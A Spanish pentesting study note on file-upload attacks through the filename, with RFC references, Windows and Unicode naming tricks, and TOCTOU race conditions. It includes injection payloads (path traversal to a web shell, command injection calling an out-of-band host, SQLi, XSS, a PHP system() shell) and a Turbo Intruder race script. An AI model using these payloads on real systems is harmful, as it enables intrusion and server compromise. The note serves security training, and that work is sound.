---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - File-Upload
Descripción: "El nombre del fichero es el dato que el atacante controla por completo y que más capas atraviesa, y la ventana entre guardar y validar es explotable con fiabilidad"
Fecha de actualización: 2026-12-15
Nota previa: "[[08 - Archivos comprimidos y documentos - ZIP Slip, symlinks y XXE en OOXML]]"
Nota siguiente: "[[10 - El fichero servido - sniffing, Content-Disposition y Service Workers]]"
Area: "[[File Upload.base|File Upload]]"
---

De todo lo que viaja en una subida, <mark style="background: #ADCCFFA6;">el `filename` es el dato que el atacante controla al 100 % y el que atraviesa más capas</mark>: lo tocan el parser de `multipart`, el validador, la función que escribe en disco, la query que lo guarda en base de datos, el comando que procesa la imagen, la plantilla que lo pinta en la UI y la cabecera que lo devuelve al descargar. Cada una de esas capas es un sink distinto con un escape distinto, y las discrepancias **entre** ellas son el origen de media docena de bypasses.

# Lo que dicen las especificaciones (y por qué importa)

Conviene conocer la norma, porque la mitad de los bypasses viven justo en lo que la norma **prohíbe** y algunos frameworks aceptan igual.

`multipart/form-data` lo define [RFC 7578](https://www.rfc-editor.org/info/rfc7578), que hereda de RFC 2183 §2.3 la instrucción para el receptor: *"do not use the file name blindly, check and possibly change to match local file system conventions if applicable, and **do not use directory path information** that may be present"*.

> [!important]+ `filename*` en un upload es una discrepancia de parser, no una extensión legítima
> Se recomienda mucho como bypass sin explicar por qué funciona. La razón es que **está prohibido**: RFC 7578 §4.2 dice que el parámetro `filename*` *"MUST NOT be used"* en `multipart/form-data`, y [RFC 8187](https://www.rfc-editor.org/info/rfc8187) —que obsoleta a RFC 5987— confirma que su codificación *"does not apply to message payloads transmitted over HTTP, such as when using the media type `multipart/form-data`"*.
>
> <mark style="background: #8000E1A6;">Consecuencia operativa: si envías **los dos** parámetros, cada capa puede quedarse con uno distinto</mark>. Un WAF que valida `filename="foto.jpg"` y un framework que prefiere `filename*=UTF-8''shell.php` discrepan, y por la grieta pasa el payload:
> ```http
> Content-Disposition: form-data; name="file"; filename="foto.jpg"; filename*=UTF-8''shell.php
> ```
> Pruébalo también al revés (el orden importa en parsers ingenuos) y con el `*` solo. Esta familia de desacuerdos —`multipart`, JSON y XML— es justo lo que cataloga el paper [WAFFLED](https://arxiv.org/abs/2503.10846), con 1207 bypasses documentados.

Para el otro extremo, el de la **respuesta**, la referencia es [RFC 6266 §4.3](https://www.rfc-editor.org/rfc/rfc6266#section-4.3) —que, ojo, **no** aplica a las partes de un `multipart`, solo a la cabecera de respuesta—. Su redacción es la mejor guía de endurecimiento que existe para un nombre de fichero: *"It is essential that recipients treat the specified filename as **advisory only**"*, *"Recipients MUST NOT be able to write into any location other than one to which they are specifically entitled"*, y la receta concreta: quedarse solo con el **último segmento** de la ruta (considerando `\` y `/` como separadores), eliminar caracteres de control y espacios al principio y al final, e ignorar o sustituir nombres como `.`, `..`, `~`, `|` y los nombres de dispositivo.

<mark style="background: #FFB8EBA6;">Todo bypass de nombre de fichero es, literalmente, una de esas recomendaciones que el objetivo no aplicó</mark>. Esa lista es tu checklist de pruebas.

# Dónde acaba el nombre, y qué inyectar en cada sitio

| Destino del `filename` | Clase de bug | Payload de prueba |
| - | - | - |
| Ruta del fichero en disco | **Path traversal** de escritura | `../../var/www/html/shell.php` · `..%2f..%2fshell.php` · `..%252f` · `..\..\shell.aspx` |
| Argumento de un comando | **Command injection** | `` file`id`.jpg `` · `file$(id).jpg` · `file.jpg\|\|curl x.oast.fun` · `-- -o/tmp/x.jpg` |
| Query SQL | **SQLi** | `'-(select sleep(5))-'.jpg` · `x'||pg_sleep(5)||'.jpg` |
| HTML de la galería / listado | **Stored XSS** | `"><img src=x onerror=alert(document.domain)>.jpg` |
| Cabecera `Content-Disposition` | **Header injection / descarga forzada** | CR/LF (`%0d%0a`), comillas sin escapar |
| Plantilla server-side | **SSTI** | `{{7*7}}.jpg` · `${7*7}.jpg` |
| Log que luego se incluye | **Log poisoning → [[00 - Introducción a File Inclusion\|LFI]]** | `<?php system($_GET[0]); ?>.jpg` |

> [!tip]+ El guion inicial: inyección de argumentos sin inyección de comandos
> Un nombre que empieza por `-` no inyecta un comando, pero sí **una opción** al binario que lo reciba. Si el servidor hace `convert <entrada> <salida>`, un fichero llamado `-write` o `--help` cambia el comportamiento de ImageMagick; con `ffmpeg`, `-f` o `-i` redefinen el formato de entrada. <mark style="background: #FF5582A6;">Es un vector real y se cuela por validadores que solo buscan metacaracteres de shell</mark>, porque `-` no lo es. Pruébalo siempre que detectes procesamiento con un binario externo.

# Trucos por sistema de ficheros

**Windows** es donde más grietas hay, y [la documentación de Microsoft](https://learn.microsoft.com/en-us/windows/win32/fileio/naming-a-file) las enumera mejor que cualquier *cheat sheet*:

- **Nombres de dispositivo reservados**: `CON`, `PRN`, `AUX`, `NUL`, `COM1`–`COM9`, `LPT1`–`LPT9`, y —detalle que casi nadie recoge— **`COM¹`, `COM²`, `COM³`, `LPT¹`, `LPT²`, `LPT³`** con dígitos en superíndice, reservados *"in every directory"*. Además, el nombre seguido de extensión sigue siendo el dispositivo: *"NUL.txt and NUL.tar.gz are both equivalent to NUL"*. Subir `NUL.jpg` provoca un comportamiento que delata el stack y a veces un error verboso con la ruta.
- **Punto o espacio final**: la doc dice *"Do not end a file or directory name with a space or a period"*, y la razón es que Win32 los **elimina** al normalizar. `shell.php.` y `shell.php ` se guardan como `shell.php` — y el validador vio otra cosa.
- **ADS de NTFS**: `shell.aspx::$DATA` referencia el *stream* por defecto, así que el fichero se escribe como `shell.aspx` con el contenido. (La variante `shell.aspx:.jpg` crea `shell.aspx` **vacío** y manda el contenido a un stream alternativo: menos útil, pero confirma que hay NTFS detrás.)
- **Nombres cortos 8.3**: `WEB~1.CON` referencia `web.config`. Útil para tocar ficheros cuyo nombre largo está en una blacklist.
- **`\\?\`**: el prefijo que *"tells the Windows APIs to disable all string parsing"* — desactiva toda la normalización, incluido el recorte de puntos finales.
- **Caracteres reservados**: `< > : " / \ | ? *`, el byte nulo y los códigos 1–31. Provocan errores que, con suerte, filtran la ruta absoluta del directorio de subidas.

En **Linux** casi todo vale salvo `/` y el byte nulo, así que el juego está en la **longitud**. Hay un máximo por componente y otro por ruta completa; consúltalos en el objetivo con `getconf NAME_MAX /` y `getconf PATH_MAX /` en vez de asumir cifras. <mark style="background: #FFB86CA6;">Lo explotable es el **truncado**</mark>: si la app añade un sufijo (`_thumb`, un hash, un timestamp) a un nombre ya al límite, el sufijo se pierde al escribir y el fichero queda con la extensión que tú elegiste. Envía nombres de 250, 255 y 260 bytes y compara el nombre guardado.

**Unicode** da dos vectores más:

- **Normalización**: si una capa normaliza a NFC/NFKC y otra no, un carácter compuesto puede convertirse en otro al escribir. El caso clásico son los *fullwidth* (`．` U+FF0E) que algunas librerías mapean a `.` al normalizar.
- **Override de dirección**: `U+202E` (RIGHT-TO-LEFT OVERRIDE) invierte la presentación del texto que le sigue. `factura‮gpj.php` se **muestra** como `facturaphp.jpg` en la UI, pero termina en `.php` en disco. No salta validadores server-side, pero sí al humano que revisa la lista de subidas, y es el truco que usan los adjuntos maliciosos en correo.

# Forzar que el servidor revele dónde guarda

Antes de poder invocar lo subido hay que saber dónde aterrizó. Provocar errores es más rápido que fuzzear:

1. **Colisión**: sube dos veces el mismo nombre. Un `move_uploaded_file(): failed` o un `IOException` suele traer la ruta absoluta.
2. **Nombre ilegal para el SO**: `NUL.jpg` en Windows, un nombre de 5.000 bytes, un `?` o un `*`.
3. **Traversal fuera del volumen**: `../../../../../../../x.jpg` — si falla, el mensaje a veces imprime la ruta resuelta.
4. **Extensión que el procesador rechaza**: un `.jpg` corrupto hace que la librería de imagen escupa la ruta temporal (`/tmp/phpXXXXXX`), que a su vez revela el `upload_tmp_dir`.

Si nada de eso funciona, quedan la [[00 - Introducción a File Inclusion|LFI]] o el XXE del SVG para leer la configuración, y el fuzzing de directorio de la [[12 - Detección y metodología en entornos reales|metodología de detección]].

# Race conditions (TOCTOU)

El segundo frente de esta nota es temporal. Un patrón de validación inseguro pero muy frecuente:

```text
1. move_uploaded_file()  → /uploads/avatar.php    ← el fichero YA es accesible por HTTP
2. checkFileType()       → analiza el contenido
3. unlink()              → lo borra si es malicioso
```

<mark style="background: #8000E1A6;">Entre el paso 1 y el 3 hay una ventana de milisegundos en la que el web shell existe y se puede ejecutar</mark>. Y hay una segunda ventana, aún menos conocida: mientras el fichero se está **escribiendo**, ya es legible, así que una subida grande amplía la ventana a propósito.

Ganar esa carrera a mano es inviable. Lo que la vuelve fiable es el **single-packet attack** ([James Kettle, Black Hat USA 2023](https://portswigger.net/research/smashing-the-state-machine)): empaquetar decenas de peticiones HTTP/2 en un único segmento TCP, de modo que lleguen al servidor en el mismo instante y se elimine el *jitter* de red.

```python
# Turbo Intruder — subir y acceder en la misma ráfaga
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)
    engine.queue(target.req, gate='race')              # la subida
    for i in range(20):
        engine.queue(followupRequest, gate='race')     # accesos al fichero
    engine.openGate('race')

def handleResponse(req, interesting):
    if 'uid=' in req.response:
        table.add(req)
```

> [!warning]+ Precondiciones y alternativa sin HTTP/2
> El single-packet attack **requiere HTTP/2** (o HTTP/3): es lo que permite meter varias peticiones completas en un paquete. Compruébalo antes con `curl -I --http2 https://target` o mirando el protocolo en Burp. Sin HTTP/2 se degrada a sincronización *last-byte* sobre HTTP/1.1 con `keep-alive` —enviar todas las peticiones menos el último byte, y luego los últimos bytes juntos—, bastante menos fiable pero suficiente si la ventana es de decenas de milisegundos.
>
> <mark style="background: #FF5582A6;">Y un detalle que arruina muchos intentos: si el nombre guardado es aleatorio (UUID), no puedes pedir el fichero durante la ventana porque no sabes su URL</mark>. El race solo es explotable cuando el nombre es predecible o te lo devuelve la respuesta de subida; si no, hay que buscar otra primitiva.

## Otras carreras en el mismo flujo

- **Subida por trozos / reanudable** (`tus`, `Content-Range`, multipart chunked): el servidor reensambla los trozos y valida *después*. Enviar el último trozo dos veces, o pedir el fichero entre el reensamblado y la validación, salta el filtro. Lo tratamos con el resto de transportes en [[11 - Subida directa a almacenamiento - presigned, POST policy, SAS y tus|subida directa a almacenamiento]].
- **Renombrado post-validación**: apps que guardan como `.tmp`, validan y renombran a la extensión final. Si la extensión final la decide el `Content-Type` y el contenido ya pasó, hay un desacoplamiento explotable.
- **Antivirus asíncrono**: el fichero se publica y el escaneo llega después, en un *worker*. La ventana ya no es de milisegundos sino de segundos — y el *worker* corre sin WAF delante.

> [!info]+ Fuentes
> - [RFC 7578 §4.2 y §7](https://www.rfc-editor.org/info/rfc7578) (prohibición de `filename*`, manejo del nombre) · [RFC 6266 §4.3](https://www.rfc-editor.org/rfc/rfc6266#section-4.3) (nombre "advisory only", recorte de segmentos) · [RFC 8187](https://www.rfc-editor.org/info/rfc8187)
> - [Microsoft Learn — Naming Files, Paths, and Namespaces](https://learn.microsoft.com/en-us/windows/win32/fileio/naming-a-file) (nombres reservados, punto/espacio final, `\\?\`)
> - [PortSwigger Research — Smashing the State Machine](https://portswigger.net/research/smashing-the-state-machine) (single-packet attack) y su [lab de upload por race condition](https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-race-condition)
> - [WAFFLED (arXiv 2503.10846)](https://arxiv.org/abs/2503.10846) — bypasses de WAF por discrepancia de parseo en `multipart`/JSON/XML
> - [PayloadsAllTheThings — Upload Insecure Files](https://swisskyrepo.github.io/PayloadsAllTheThings/Upload%20Insecure%20Files/)

Hasta aquí, el fichero entrando. La otra mitad del problema es qué pasa cuando el servidor lo **devuelve**: [[10 - El fichero servido - sniffing, Content-Disposition y Service Workers]].
